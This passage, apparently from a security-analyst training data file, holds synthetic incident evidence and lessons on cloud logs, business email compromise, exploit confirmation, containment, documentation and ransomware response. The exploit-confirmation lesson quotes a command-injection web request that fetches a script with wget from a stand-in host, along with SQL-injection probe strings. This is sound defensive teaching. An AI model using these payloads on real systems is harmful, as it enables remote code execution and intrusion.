        doesNotProve: 'What left the account beyond the audit\'s object counts — egress volume needs VPC flow logs + the data itself',
        correlateWith: ['GuardDuty findings for the same window', 'VPC flow logs (egress sizing)', 'the CI system\'s own logs (was ci-deploy\'s key stolen?)'],
      },
      {
        label: 'Entra sign-in — the identity-side equivalent', source: 'Entra ID sign-in logs (synthetic training data)',
        kind: 'entra',
        content: `# Sign-in log excerpt (synthetic):

09:12:29  user j.abiodun@corp.example
  IP: 203.0.113.201 (network class: residential broadband)
  Location: new country (no prior history for user)
  Client app: Browser; Platform: Windows
  MFA: satisfied (method: push, at 09:12:27 — 1 push, 1 success)
  CA policy: applied (require MFA — passed)
  Sign-in status: Success
  Device: not registered ("unmanaged device" flag)

10:31:17  user j.abiodun
  App: Productivity Suite Pro (third-party)
  Sign-in type: interactive (OAuth authorization code flow)
  IP: 203.0.113.201 (same)
  Consent: granted (Mail.Read, offline_access)

READING (the L2 pattern recognition):
- new country + unmanaged device + satisfied MFA = the session
  is AUTHENTICATED but the AUTHENTICATOR may be the attacker
  (AiTM cookie replay satisfies MFA checks silently).
- The MFA "satisfied" field answers "did the policy pass",
  NOT "did the legitimate human participate".
- The 10:31 OAuth grant from the same session = the attacker
  converting session access into durable app access.`,
        fields: [
          { name: 'MFA: satisfied (method: push)', meaning: 'policy compliance ≠ human presence: replayed sessions carry the satisfied state with them' },
          { name: 'unmanaged device flag', meaning: 'device-trust absence: another stackable signal, weak alone' },
          { name: 'the OAuth grant 80 minutes later', meaning: 'the conversion move: session → offline_access app persistence (links to the identity lesson)' },
        ],
        proves: 'How identity-plane reading reconstructs an AiTM-class compromise: signals stacked, never single-signal verdicts',
        doesNotProve: 'Cookie theft as the mechanism specifically — that needs the phishing-infrastructure correlation; the log proves the session properties',
        correlateWith: ['the phishing mail/click timeline (delivery evidence)', 'mailbox audit for post-access behavior', 'conditional access policy definitions'],
      },
    ],
    interview: [
      'Which cloud log answers "did they read the data" — and why is it often missing?',
      'What is the actor-type/context mismatch signal in cloud audit logs? Give an example.',
      'Why does "MFA: satisfied" in a sign-in log not prove the legitimate user participated?',
    ],
    refs: [
      { label: 'AWS CloudTrail documentation — management vs data events, userIdentity semantics', note: 'the audit source\'s own field definitions' },
      { label: 'Microsoft Learn — Entra ID sign-in log schema (device, MFA, conditional access fields)', note: 'the identity-side field semantics' },
    ],
    summary: {
      keyPoints: [
        'Cloud evidence = audit trails you enable in peacetime; data-plane events decide the impact question.',
        'Actor type vs context (console logins for machine identities, key usage from wrong compute) is primary signal.',
        'Export relevant windows to immutable storage immediately — provider retention expires mid-case otherwise.',
        'MFA-satisfied proves policy compliance, not human presence — replayed sessions carry the state.',
      ],
      next: 'Next: business email compromise and payment fraud — the identity-plus-process investigation that costs organizations more than ransomware.',
    },
  },

  'l2-18': {
    intro: 'BEC is the highest-cost attack class most organizations face, and it barely touches technology: compromised mailboxes, social engineering on payment processes, and patience. The investigation spans identity, mailbox audit, mail flow and the human process being abused. The on-shift problem: confirm the compromise, reconstruct the manipulation (what did the attacker send, to whom, claiming what), scope the financial exposure, and support recovery of funds — where minutes matter because recall windows close fast.',
    prereqs: ['l2-07', 'l2-08'],
    baseline: [
      { context: 'Mailbox audit events', normal: 'Legitimate delegate access (executive assistants documented), mobile sync from registered devices, expected search volumes', suspicious: 'Access from the intrusion ASN, mailbox rule creation (forward/delete/move), OAuth apps with mail scopes, suspicious search bursts ("invoice", "payment", "wire")', note: 'The search terms are reconnaissance of the payment process — attackers study before they strike' },
      { context: 'Payment-process manipulation', normal: 'Vendor banking changes through the documented verification workflow with callbacks to known numbers', suspicious: 'Urgent "bank detail change" requests referencing real invoices/vendors/amounts, timed to payment runs, with instructions to keep the change quiet', note: 'The manipulation reuses real process vocabulary — the anomaly is the bypassed verification step, not the request itself' },
      { context: 'Timeline pressure', normal: 'Investigation proceeds at evidence-availability speed with stakeholders updated on cadence', suspicious: 'Delays in freezing/recalling while investigation completes — the recall window (hours) closes faster than certainty arrives', note: 'BEC response runs two tracks in parallel: evidence investigation AND immediate finance notification — waiting for forensic certainty costs money' },
    ],
    evidence: [
      {
        label: 'The BEC pattern, reconstructed from mailbox audit', source: 'M365 unified audit log (synthetic training data)',
        kind: 'm365',
        content: `# Mailbox audit for cfo-assistant@corp.example (synthetic):

DAY 1-3 (reconnaissance — quiet, easy to miss):
  SearchQueryPerformed: "invoice", "payment", "wire", "bank"
    x140 searches over 2 days (from the compromised session)
  MailItemsAccessed: reads of vendor-correspondence folder
    x890 items

DAY 4 (the strike):
  16:41  Send (as cfo-assistant, to ap-team@corp.example):
    Subject: "Meridian vendor — bank detail change (urgent)"
    Body: names real vendor, real open invoice #INV-8841,
    real amount ($46,300), new "bank" details, "please process
    before Friday close; call me on my cell for any questions
    (number belongs to the attacker's burner, not the CFO)"
  17:02  New-InboxRule created on the cfo-assistant mailbox:
    name: ".", condition: subject-contains "Meridian",
    action: moveToFolder "RSS Feeds" (hides replies from view)

DAY 5 (our investigation, after AP queried the request):
  09:15  case opened; 09:18 finance notified (recall initiated
    on the DAY-4 payment — inside the recall window by hours)`,
        fields: [
          { name: 'the search-query burst', meaning: 'attacker reconnaissance of the payment process — visible in audit BEFORE any fraud attempt' },
          { name: 'the Send event', meaning: 'the manipulation artifact: real vendor, real invoice, real amount — process vocabulary weaponized' },
          { name: 'New-InboxRule "." + moveToFolder', meaning: 'reply-hiding: the classic BEC persistence so the victim never sees responses' },
          { name: 'recall-window timing', meaning: 'the parallel-track rule: finance notified at 09:18 while investigation continued — evidence does not gate the recall' },
        ],
        proves: 'The complete BEC anatomy from audit evidence: recon → strike → concealment, with timestamps for the fraud case',
        doesNotProve: 'The payment was made or recalled successfully — that is the finance-system record; the audit proves the manipulation',
        correlateWith: ['the AP system\'s payment record', 'the burner number (carrier/fraud path)', 'the initial compromise evidence (phishing timeline)'],
      },
      {
        label: 'The two-track response — investigation and finance in parallel', source: 'Case coordination log (synthetic training data)',
        kind: 'other',
        content: `BEC RESPONSE — TWO TRACKS, STARTED SIMULTANEOUSLY:

TRACK A — FINANCE (minutes matter):
  T+0min   notify AP + treasury: name the specific payment,
           vendor, amount, account details to watch
  T+5min   bank recall request initiated (window: hours)
  T+30min  verification-call procedure activated for ALL
           pending bank-detail changes (process freeze)
  T+2h     recall status: PARTIAL (received-back confirmed for
           the largest transfer; one smaller transfer settled)

TRACK B — INVESTIGATION (evidence matters):
  T+0min   mailbox audit pull (the Day 1-5 record above)
  T+10min  credential containment: password reset + session
           revocation + MFA re-registration
  T+30min  rule + consent sweep (the "." rule removed; the
           OAuth grant from the identity lesson revoked)
  T+2h     scope: which other mailboxes show the same recon
           pattern (search-burst hunt) -> 1 more mailbox,
           caught in DAY-1 (no fraud attempt yet) -> contained

HANDOFF TO PREVENTION (the process finding):
  the verification callback used the NUMBER FROM THE EMAIL —
  the control failed because it authenticated the attacker's
  channel. Fix: callbacks to NUMBERS ON FILE, never from the
  request. Filed with process owners with this case attached.`,
        fields: [
          { name: 'TRACK A T+0..T+2h', meaning: 'the money track: recall and freeze proceed on SUSPICION — certainty is not the gate' },
          { name: 'TRACK B containment order', meaning: 'credentials → rules → consents: the full identity-cleanup sequence, not just the password' },
          { name: 'the scope hunt (search bursts)', meaning: 'recon patterns as detection: finding the SECOND mailbox in Day-1 prevented fraud #2' },
          { name: 'HANDOFF finding', meaning: 'the process vulnerability named precisely: the control authenticated the attacker\'s channel — the durable fix' },
        ],
        proves: 'Parallel-track BEEC response: financial damage control and forensic investigation running simultaneously without blocking each other',
        doesNotProve: 'Full fund recovery — recall outcomes belong to the banks; the case records what was attempted and when',
        correlateWith: ['bank recall records', 'carrier/fraud team for the burner number', 'process owners for the callback-procedure fix'],
      },
    ],
    interview: [
      'Reconstruct a BEC campaign from mailbox audit evidence: the three phases and their signatures.',
      'Why does the finance track run on suspicion rather than forensic certainty?',
      'Name the reply-hiding mechanism and the credential cleanup sequence that misses it when done wrong.',
    ],
    refs: [
      { label: 'Microsoft Learn — mailbox auditing in Exchange/M365 (SearchQueryPerformed, MailItemsAccessed, New-InboxRule events)', note: 'the audit events this entire investigation reads' },
      { label: 'FBI IC3 — Business Email Compromise advisories and recovery guidance', note: 'the recall-window and reporting procedures from the authority that tracks the fraud' },
    ],
    summary: {
      keyPoints: [
        'BEC anatomy: recon (search bursts) → strike (process-vocabulary manipulation) → concealment (inbox rules).',
        'Two-track response: finance recall on suspicion immediately; forensic investigation in parallel.',
        'Identity cleanup is more than passwords: rules, OAuth consents, MFA methods all need the sweep.',
        'The durable fix is process-side: callbacks to numbers on file, never from the request.',
      ],
      next: 'Next: vulnerability management for responders — the exploit-in-the-wild cases where vuln data and incident response meet.',
    },
  },

  'l2-09': {
    intro: 'When an incident begins with a exploited vulnerability, L2 connects two worlds: the case evidence and the vulnerability record (CVE, patch state, workaround). Responders need to confirm exploitation method, find every vulnerable asset (not just the exploited one), and drive the emergency-patch work that ends the incident\'s supply of new victims. The on-shift problem: turn a CVE into a complete asset list, and turn exploit evidence into confirmation that THIS vulnerability was the entry.',
    prereqs: ['l1-23', 'l2-12'],
    baseline: [
      { context: 'Exploitation confirmation', normal: 'Web/app logs showing the known exploit pattern (specific paths, payloads, error signatures) matching the CVE advisory', suspicious: 'Assumed exploitation because the version is vulnerable and the host is compromised — version match is opportunity, not method', note: 'Confirm the METHOD: the exploit leaves request-level fingerprints the advisory documents; find them or say "entry method unconfirmed"' },
      { context: 'Vulnerable-asset discovery', normal: 'Version data from CMDB + authenticated scanning, cross-checked, complete', suspicious: 'Asset lists from a single stale source; shadow deployments and forgotten DR replicas missing — becoming tomorrow\'s re-entry points', note: 'The incident is not contained while any vulnerable-reachable instance exists; completeness is the deliverable' },
      { context: 'Emergency patching', normal: 'Out-of-band patch windows with rollback plans, verification scans after', suspicious: 'Patching only the exploited hosts ("the rest are fine") — the attacker returns through an unpatched sibling, the classic re-compromise', note: 'Estate-wide first, exploited hosts get reimaging (assume persistence); document the patch-verification scan results' },
    ],
    evidence: [
      {
        label: 'Exploitation confirmation — matching evidence to advisory', source: 'Case worklog (synthetic training data)',
        kind: 'other',
        content: `CASE: intrusion via web-app; CVE-2026-12345 suspected
(synthetic CVE: ExampleSoft Gateway RCE).

ADVISORY-SPECIFIED EXPLOIT SIGNATURE:
  requests to /admin/geojson?service=... with the specific
  payload suffix ';wget hxxp://...' documented in the vendor
  advisory; 500-then-200 transition pattern on success.

EVIDENCE FROM THE WEB LOGS (found):
  03:44:12  "GET /api/v1/items?id=1"          200  (normal)
  03:44:19  "GET /api/v1/items?id=1'"         500  <- probe
  03:44:25  "GET /api/v1/items?id=1' AND 1=1--" 200  <- test
  ... the boolean-pair pattern from the L1 web lesson ...
  04:01:09  "GET /admin/geojson?service=x;
             wget hxxp://198.51.100.20/x.sh"  200  <- the
             advisory-specific path+payload, SUCCESS

CONFIRMATION LOGIC (as written in the case):
  1. version: vulnerable (4.2.1, in-range) — OPPORTUNITY
  2. request sequence: SQLi recon (03:44) then the exact
     advisory payload on the exact path (04:01) — METHOD
  3. post-exploitation: x.sh download + execution in process
     evidence at 04:01:31 — IMPACT
  Conclusion: exploitation via CVE-2026-12345 CONFIRMED with
  the three-element chain. (Version alone would have been
  "consistent with", not confirmed.)`,
        fields: [
          { name: 'opportunity/method/impact chain', meaning: 'the confirmation structure: vulnerable version + documented exploit signature + executed impact' },
          { name: 'the exact advisory payload match', meaning: 'the promotion from "consistent" to "confirmed": the specific documented fingerprint present in YOUR logs' },
          { name: 'the explicit conclusion phrasing', meaning: 'calibrated language: what the three elements license, and what version-alone would not' },
        ],
        proves: 'Entry-method confirmation done properly — the difference between knowing and assuming',
        doesNotProve: 'That no OTHER entry was used — persistence sweep still runs regardless; one confirmed entry does not close the hunt for others',
        correlateWith: ['the vendor advisory (signature source)', 'process evidence for the payload execution', 'the full web-log review for other paths'],
      },
      {
        label: 'The complete vulnerable-asset hunt', source: 'Case worklog (synthetic training data)',
        kind: 'query',
        content: `# The deliverable: EVERY instance of the vulnerable service.

SOURCES QUERIED (with what each caught):
 1. CMDB (service-owned records):        7 instances
 2. Authenticated vulnerability scan:    9 instances (+2 the
    CMDB missed — shadow installs on team servers)
 3. Network discovery (port/service
    fingerprinting of the address space): 11 instances (+2
    MORE: DR replicas the scan cycle hadn't reached)
 4. Cloud inventory (API-pulled):        +1 (a forgotten
    test instance in a dev subscription)

RECONCILIATION (the honest math):
  union of all sources: 12 instances
  - already patched (emergency window day 1): 3
  - exploited (confirmed): 1  -> reimage, not patch
  - vulnerable-reachable: 8  -> emergency patch queue
  Instances by criticality: 2 internet-facing (FIRST),
  6 internal.

PROCESS FINDING (filed): the 3 "extra" instances from
sources 3-4 — every one was a potential re-entry. The CMDB
undercounts; discovery+scan+cloud-inventory union is the
minimum for completeness during incidents.`,
        fields: [
          { name: 'the four-source union', meaning: 'completeness comes from source triangulation; any single inventory undercounts' },
          { name: 'exploited → reimage, not patch', meaning: 'patching a compromised host preserves the compromise: the response-side rule' },
          { name: 'PROCESS FINDING', meaning: 'the permanent improvement: the incident proved the inventory gap; the fix outlives the case' },
        ],
        proves: 'The vulnerable-asset hunt as a defensible completeness claim — with the numbers and sources shown',
        doesNotProve: 'That the union found literally everything — it proves diligence and source coverage; the finding honestly targets the residual risk',
        correlateWith: ['the patch-management system', 'the emergency change process', 'post-patch verification scans'],
      },
    ],
    interview: [
      'Version is vulnerable and the host is compromised. What more do you need before writing "exploited via CVE-X"?',
      'How do you build the complete vulnerable-asset list, and why does the CMDB alone fail?',
      'Why does an exploited host get reimaged while its siblings get patched?',
    ],
    refs: [
      { label: 'NIST SP 800-40r4 — Enterprise Patch Management Technologies', note: 'the patching-side framework responders drive during incidents' },
      { label: 'CISA KEV catalog and vendor advisories (exploit signatures)', note: 'the signature sources for exploitation confirmation' },
    ],
    summary: {
      keyPoints: [
        'Exploitation confirmation = opportunity + method (advisory signature in your logs) + impact; version match alone is "consistent with".',
        'Complete asset lists come from source unions (CMDB + scan + discovery + cloud inventory); single sources undercount.',
        'Exploited hosts get reimaged; siblings get patched; internet-facing first.',
        'Inventory gaps found mid-incident become permanent process findings.',
      ],
      next: 'Next: containment, eradication and recovery — the decision discipline that ends incidents without ending evidence.',
    },
  },

  'l2-10': {
    intro: 'Containment ends the bleeding; eradication removes the roots; recovery returns the business. L2 owns the technical spine of all three, and every decision in them balances four things: stopping the attacker, preserving evidence, keeping the business running, and not tipping the adversary into destructive flight. The on-shift problem: choose containment actions proportionate to confirmed scope, sequence them so evidence survives, and define done for each phase so incidents do not linger for months.',
    prereqs: ['l1-13', 'l2-13'],
    baseline: [
      { context: 'Containment scope', normal: 'Actions bounded to confirmed-affected assets/accounts, with documented rationale for each boundary', suspicious: 'Estate-wide lockdowns on single-host evidence (business damage without investigation need); OR minimal containment while spread continues (the opposite failure)', note: 'Proportionality is the discipline: every action gets its "why this scope" line; over- and under-containment both get people paged' },
      { context: 'Eradication completeness', normal: 'Persistence sweep + credential rotation + entry-point fix + reimage-for-compromised, verified by watch windows', suspicious: '"We removed the malware" — persistence classes unswept, credentials unrotated, entry vulnerability still open: the re-compromise setup', note: 'Eradication is a checklist with verification: sweep everything, rotate everything burned, fix the door, then PROVE cleanliness over time' },
      { context: 'Recovery posture', normal: 'Staged restoration with enhanced monitoring and defined watch periods; business verifies function', suspicious: 'Full restoration to pre-incident monitoring (lost detection coverage at the exact wrong time); or recovery blocked awaiting perfect certainty', note: 'Recovery runs WITH heightened monitoring — the watch window is where re-compromise gets caught, so it cannot be the quiet period' },
    ],
    evidence: [
      {
        label: 'A containment decision, documented to survive review', source: 'Case log (synthetic training data)',
        kind: 'other',
        content: `CONTAINMENT DECISION RECORD — INC-2262 (synthetic)

CONFIRMED SCOPE (evidence-linked):
  2 workstations compromised (Sysmon chains, memory images)
  2 credentials stolen (LSASS findings: m.chen local +
    svc_backup domain)
  1 OAuth grant active (j.abiodun mailbox access)
  entry: phishing campaign (4 recipients, 2 clicked, 2
    compromised by different paths)

ACTIONS TAKEN (with scope rationale):
  A1 isolate BOTH workstations via EDR
      scope: confirmed-compromised; rationale: active C2 on
      both; memory captured first per runbook
  A2 rotate m.chen + svc_backup; revoke all sessions
      scope: confirmed-stolen credentials; rationale: LSASS
      evidence; NOT rotating estate-wide (no evidence of
      wider credential theft — documented decision)
  A3 revoke OAuth grant + delete consent
      scope: confirmed persistence; rationale: audit evidence
  A4 block C2 IPs/domains at egress
      scope: 2 IPs + 5 domains (case IOCs only — NOT the
      vendor's full list; rationale: proportionality +
      false-positive risk on shared CDN ranges)
  A5 DO NOT reset additional exec credentials (considered,
      REJECTED: no evidence of their compromise; re-visitable
      if scope grows — decision logged with trigger conditions)

TIP-OFF CONSIDERATION: attacker checks in every 12 min; the
blocked C2 will be noticed within the hour. Accepted risk:
containment value exceeds stealth value at this scope.`,
        fields: [
          { name: 'CONFIRMED SCOPE first', meaning: 'actions are bounded BY evidence; the scope section is what makes the rest reviewable' },
          { name: 'A1-A5 with rationales', meaning: 'every action says why; every scope boundary says why not more' },
          { name: 'A5 REJECTED action', meaning: 'recording what you chose NOT to do, with re-visit triggers — the mark of a decision process rather than a reaction' },
          { name: 'TIP-OFF paragraph', meaning: 'the adversary-awareness tradeoff made explicit and accepted' },
        ],
        proves: 'Containment as documented, proportionate, revisitable decisions — the format that survives audits and post-incident review',
        doesNotProve: 'That the scope was final — A5\'s trigger conditions make growth re-visitable; containment is iterative with evidence',
        correlateWith: ['the evidence sections of the case', 'the runbook authority matrix', 'business-impact input from stakeholders'],
      },
      {
        label: 'Eradication checklist and the definition of done', source: 'Case log (synthetic training data)',
        kind: 'other',
        content: `ERADICATION CHECKLIST — INC-2262 (synthetic)

[1] PERSISTENCE: all classes swept on both hosts (the L2-13
    lesson checklist): Run key [was blocked], task, WMI
    subscription — ALL REMOVED; verified by second sweep + a
    test reboot on one host
[2] CREDENTIALS: m.chen, svc_backup rotated (done A2);
    j.abiodun rotated in the BEC track; no other credentials
    in LSASS/memory evidence — ROTATION SET COMPLETE
[3] ENTRY POINT: phishing — user-side (the reporting flow
    WORKED: this case arrived via user report); mail rules
    for gate tightening filed separately
[4] MALWARE: both hosts REIMAGED (not cleaned) — memory
    images and triage captures preserved for the record
[5] OAUTH/APP ACCESS: grant revoked (A3); consent audit of
    all 4 recipients run — no other grants (negative result
    documented)
[6] IOCs: hunted estate-wide, 90-day retro — ONE additional
    hit (sales-wks-21, backup C2) -> that host joins this
    case at item [1]

DEFINITION OF DONE (per phase):
  containment: no attacker-initiated activity observed 24h
  eradication: checklist complete + 72h clean on enhanced
    monitoring
  recovery: hosts returned 2 business days post-reimage;
    enhanced monitoring continues to DAY 30 (the watch
    window); re-compromise trigger re-opens this case`,
        fields: [
          { name: '[1]-[6] checklist', meaning: 'every eradication class with its verification method — sweep, rotate, fix, reimage, audit, retro-hunt' },
          { name: 'negative result documented', meaning: 'the consent audit found nothing — and that is WRITTEN DOWN: absence of findings is only evidence if you record the search' },
          { name: 'DEFINITION OF DONE', meaning: 'time-based criteria per phase plus the watch window — the anti-lingering discipline' },
        ],
        proves: 'Eradication as verifiable completeness with explicit done-criteria, feeding a bounded recovery',
        doesNotProve: 'Absolute absence of the attacker — the checklist proves diligence against known classes; the 30-day window exists for the unknown',
        correlateWith: ['enhanced-monitoring detections (the watch)', 'the retro-hunt results', 'reimage verification (post-build audit)'],
      },
    ],
    interview: [
      'How do you decide containment scope, and what does a rejected action with re-visit triggers buy you?',
      'List the eradication checklist classes and the verification method for each.',
      'Why does recovery include enhanced monitoring, and how long should the watch window run?',
    ],
    refs: [
      { label: 'NIST SP 800-61 — containment, eradication and recovery guidance', note: 'the phase framework this operationalizes' },
      { label: 'CIS Controls v8 — Control 17 (Incident Response Management)', note: 'the audit-view of what complete looks like' },
    ],
    summary: {
      keyPoints: [
        'Containment actions are evidence-bounded, rationalized, and their rejections are logged with triggers.',
        'Eradication checklist: persistence (all classes), credentials (all burned), entry, malware (reimage), OAuth, IOC retro-hunt.',
        'Definitions of done are time-based and verified; the recovery watch window is where re-compromise is caught.',
        'Negative results get documented — an unrecorded search is not evidence of absence.',
      ],
      next: 'Next: incident documentation and stakeholder communication at L2 — the writing that carries all of this work to the people who act on it.',
    },
  },

  'l2-11': {
    intro: 'L2 documentation is the load-bearing wall of the incident: legal timelines, regulatory clocks, root-cause analysis and every stakeholder decision trace back to what you write while tired at 03:00. This is technical writing under pressure with audit consequences — structured case records, calibrated severity language, and stakeholder briefings at three altitudes. The on-shift problem: write it right the first time, because there is no "fix it later" when the record becomes evidence.',
    prereqs: ['l1-14', 'l2-12'],
    baseline: [
      { context: 'Case record quality', normal: 'Every action/observation attributed and timestamped; hypotheses distinguished from findings; versions tracked', suspicious: 'Retroactive "reconstruction" of timelines from memory; findings and guesses interleaved without markers; edits erasing history', note: 'The record is append-friendly and hostile to rewriting: corrections are new entries that reference old ones, never silent edits' },
      { context: 'Severity/impact language', normal: 'Impact stated with scope + evidence + uncertainty; regulatory triggers identified early with counsel', suspicious: 'Doom-language for leverage ("massive breach") or minimization for comfort ("contained incident") — both corrupt the record and mislead decisions', note: 'Calibrated language is a legal control: say what is known, what is estimated, and what is unknown, each labeled' },
      { context: 'Stakeholder communications', normal: 'Three altitudes: exec (impact+decisions), management (status+needs), technical (evidence+actions), on stated cadence', suspicious: 'One technical dump forwarded to everyone; or exec silence between "we\'re on it" and "it\'s over"', note: 'The cadence promise is a commitment device — stating the next update time is part of every update' },
    ],
    evidence: [
      {
        label: 'The three-altitude briefing set', source: 'Incident communications (synthetic training data)',
        kind: 'other',
        content: `EXECUTIVE BRIEF (09:45, scheduled; next 12:00):
  WHAT HAPPENED: a phishing campaign led to two compromised
    workstations and unauthorized access to one mailbox.
  BUSINESS IMPACT: finance workstation offline (isolated);
    one mailbox accessed ~80 min; NO evidence yet of data
    removal; investigation ongoing.
  WHAT WE DID: contained both hosts, rotated exposed
    credentials, revoked the unauthorized mailbox access.
  WHAT WE NEED FROM YOU: nothing yet; decision point possible
    on customer notification within 48h pending data-access
    findings.
  NEXT UPDATE: 12:00 (scheduled).

MANAGEMENT BRIEF (same time):
  + scope detail: hosts, accounts, timeline so far
  + resource status: L2 on case, L3 consulted at 11:00
  + needs: mail-gateway log retention extension (T+2h)

TECHNICAL CASE RECORD (continuous):
  + the evidence-indexed timeline (all findings, all sources)
  + every action with actor/timestamp/result
  + open questions with the queries that would answer them`,
        fields: [
          { name: 'the exec structure', meaning: 'happened/impact/did/need/next — decision-ready without technical load' },
          { name: 'the 48h decision-point flag', meaning: 'giving executives the DECISION HORIZON, not just status: they need runway to act' },
          { name: 'management additions', meaning: 'the resource/coordination layer: who is on it, what is blocked, what arrives when' },
          { name: 'the technical record', meaning: 'the full-fidelity spine the other two altitudes summarize — never replaced by them' },
        ],
        proves: 'One incident, three altitudes, each fit for its reader — generated from a single underlying record',
        doesNotProve: 'That briefings alone manage stakeholders — the cadence discipline (and keeping it) is what the structure enables',
        correlateWith: ['the technical case record (single source)', 'legal/regulatory counsel input on notification triggers'],
      },
      {
        label: 'Calibrated language — the phrasing table', source: 'Case style guide (synthetic training data)',
        kind: 'other',
        content: `CLAIM TYPE          WRITE THIS                    NOT THIS
observed fact       "Sysmon 1 shows excel.exe      "the macro
                    spawned powershell at 09:14"    executed"
inference (high)    "the process chain is          "malware
                    consistent with macro-          delivered
                    based execution"                execution"
inference (low)     "timing suggests exfil may     "data was
                    have begun; volume analysis     exfiltrated"
                    pending"
absence finding     "no MailItemsAccessed events    "no one read
                    for this mailbox (audit         the mailbox"
                    enabled; searched 09:00-12:00)"
scope boundary      "two hosts confirmed; no        "two hosts
                    evidence of spread to servers   affected"
                    (searched: X, Y, Z)"
regulatory flag     "data-access findings may       "we had a
                    trigger notification review     breach"
                    — counsel engaged"

WHY IT MATTERS: the record outlives the incident. Merged
audit, lawsuit discovery and post-incident review all read
these exact sentences — calibrated phrasing is cheap now
and unrecoverable later.`,
        fields: [
          { name: 'observed vs inferred rows', meaning: 'the fundamental separation: what the logs show vs what you conclude — each labeled in every sentence' },
          { name: 'absence finding row', meaning: 'the disciplined negative: WHAT was searched, over WHAT window, with audit-status noted' },
          { name: 'the regulatory flag row', meaning: 'notification language frames REVIEW, not conclusion — the legal boundary respected by default' },
        ],
        proves: 'Calibrated phrasing as a repeatable standard — the table a team can adopt verbatim',
        doesNotProve: 'That calibration slows response — it is the same thinking you already do, written honestly instead of loosely',
        correlateWith: ['counsel review process for regulated cases', 'the post-incident review that consumes this record'],
      },
    ],
    interview: [
      'Give me the structure of an executive incident brief, and why the decision-horizon line matters.',
      'Write the difference between an absence finding and an assumption — exact phrasing.',
      'Why are corrections appended rather than edited in a case record?',
    ],
    refs: [
      { label: 'NIST SP 800-61 — communication and documentation requirements across the lifecycle', note: 'the minimum standards your formats exceed' },
      { label: 'CISA incident-response reporting guidance ( timelines and triggers)', note: 'the external clocks your internal documentation must serve' },
    ],
    summary: {
      keyPoints: [
        'One underlying case record feeds three briefing altitudes; none replaces the technical spine.',
        'Calibrated language separates observed/inferred/absent/scope — the phrasing table is adoptable verbatim.',
        'Every update states the next update time; corrections append, never rewrite.',
        'Regulatory language frames review, not conclusion; counsel engaged before the clock forces it.',
      ],
      next: 'Next: ransomware incident response — the playbook from first alert to recovery, where all these L2 skills run at maximum pressure.',
    },
  },

  'l2-19': {
    intro: 'Ransomware is the marathon case: hours of chaos, weeks of recovery, board-level visibility, and regulatory consequences — and the L2 playbook differs fundamentally from routine intrusions (business continuity outranks forensic completeness in specific, defined ways). The on-shift problem: recognize the precursors early (the L1 lesson, at speed), run the parallel tracks (containment, preservation, recovery, communication), and resist the two classic failures — negotiating before understanding, and destroying evidence in the rush to restore.',
    prereqs: ['l1-22', 'l2-10', 'l2-16'],
    baseline: [
      { context: 'First 60 minutes', normal: 'Isolation of affected segment, backup protection verified, evidence capture on representative hosts, war-room opened', suspicious: 'Server reboots/reimages "to try to fix it" (destroys volatile + disk state); backup systems left connected; single-host focus while encryption spreads laterally', note: 'The counterintuitive rule: STOP the spread FIRST, but by SEGMENT isolation — not by powering through recovery on live-encrypted infrastructure' },
      { context: 'Backup integrity', normal: 'Offline/immutable copies verified BEFORE any restore talk; restore tests on isolated infrastructure', suspicious: 'Restores attempted while the adversary still holds access (re-encryption of restored data); backups assumed good without verification', note: 'The attacker\'s first target is the backup; the responder\'s first verification is whether that attack succeeded' },
      { context: 'Ransom/negotiation posture', normal: 'Executive + legal + law-enforcement consultation; NO technical team member communicates with the actor; payment decisions are executive/legal', suspicious: 'Analysts responding to leak-site or actor contact; paying before scoping what was stolen (double extortion economics)', note: 'The L2 boundary: you produce the facts (what was encrypted, what was taken, what decryptors exist publicly) — the decision is not yours, and the record must show that separation' },
    ],
    evidence: [
      {
        label: 'The first-hour playbook, as executed', source: 'Major-incident log (synthetic training data)',
        kind: 'other',
        content: `RANSOMWARE RESPONSE — FIRST HOUR (synthetic timeline)

T+00 (22:41)  mass-encryption detections on file-cluster
T+02  SEGMENT isolation: file VLANs cut at the switch (NOT
      host-by-host — spread is network-rate; segmentation
      beats per-host isolation for worm-class events)
T+04  backup systems: replication PAUSED, immutable copies
      verified intact (the attacker's vssadmin/backup-kill
      attempts at 22:41:14 FAILED against the offline tier)
T+07  evidence: memory + triage capture on 2 representative
      hosts (NOT all — speed over completeness, documented)
T+09  ransom note photographed/preserved; sample encrypted
      files + the encryptor binary bagged for analysis
T+12  war room: IR lead, infra, legal, comms; exec brief
      scheduled T+30
T+18  family identification (note + encryptor traits ->
      "ExampleCrypt" — public decryptor EXISTS for v1-3, our
      sample is v4: no public decryptor)
T+30  exec brief: scope (encrypted: file cluster, 2 shares;
      NOT touched: DB tier — segmentation held), data-stolen
      assessment (37 MB egress observed pre-encryption: double
      extortion LIKELY, unconfirmed), decryption options,
      business-continuity options, regulatory clock started
T+44  law-enforcement report initiated (per policy)
T+51  restore-from-immutable tested on isolated infra: clean
      (backup integrity CONFIRMED at restore level, not just
      existence level)`,
        fields: [
          { name: 'T+02 segment isolation', meaning: 'the speed lesson: for worm-class spread, network-rate containment beats per-host EDR actions' },
          { name: 'T+04 backup verification', meaning: 'the attacker targets backups first; verifying the offline tier\'s survival is the second action, not an afterthought' },
          { name: 'T+07 representative capture', meaning: 'proportionate forensics under fire: 2 hosts documented deeply beats 40 hosts not at all' },
          { name: 'T+30 brief contents', meaning: 'the decision package: scope, theft assessment (labeled), options, clocks — the L2 deliverable in a ransomware case' },
        ],
        proves: 'The first hour as parallel tracks executed with documented tradeoffs (speed vs completeness, each decision recorded)',
        doesNotProve: 'Full scope at T+60 — encrypted-by-count and stolen-data verification continue; the brief says UNCONFIRMED where it is',
        correlateWith: ['the immutable backup tier', 'family intel (decryptor availability)', 'egress telemetry for the theft assessment'],
      },
      {
        label: 'Double extortion — the data-theft assessment', source: 'Case analysis (synthetic training data)',
        kind: 'netflow',
        content: `QUESTION: was data stolen before encryption?
(the question that decides the notification posture)

EVIDENCE ASSEMBLED:
 1. SRUM (from a captured host, per the artifacts lesson):
    locker.exe uploaded 385 MB over 22:00-23:00
 2. VPC/flow logs (the staging VM the actor used):
    22:05-22:58  egress 412 MB to 198.51.100.20
    (matches SRUM volume within compression tolerance)
 3. CloudTrail (the actor's staging bucket):
    PutObject x1,204 files, 408 MB total, 22:07-22:55
 4. Leak-site monitoring (CTI): organization named on the
    ExampleCrypt leak site 3 days later with a sample tree
    of the finance share (CONFIRMS possession, sets the
    notification facts)

ASSESSMENT (written for the record):
Data theft: CONFIRMED. ~400 MB, finance-share content,
  evidence: SRUM + flow + cloud audit (3 independent
  sources within 5% agreement) + leak-site possession.
Notification posture: counsel engaged with this assessment;
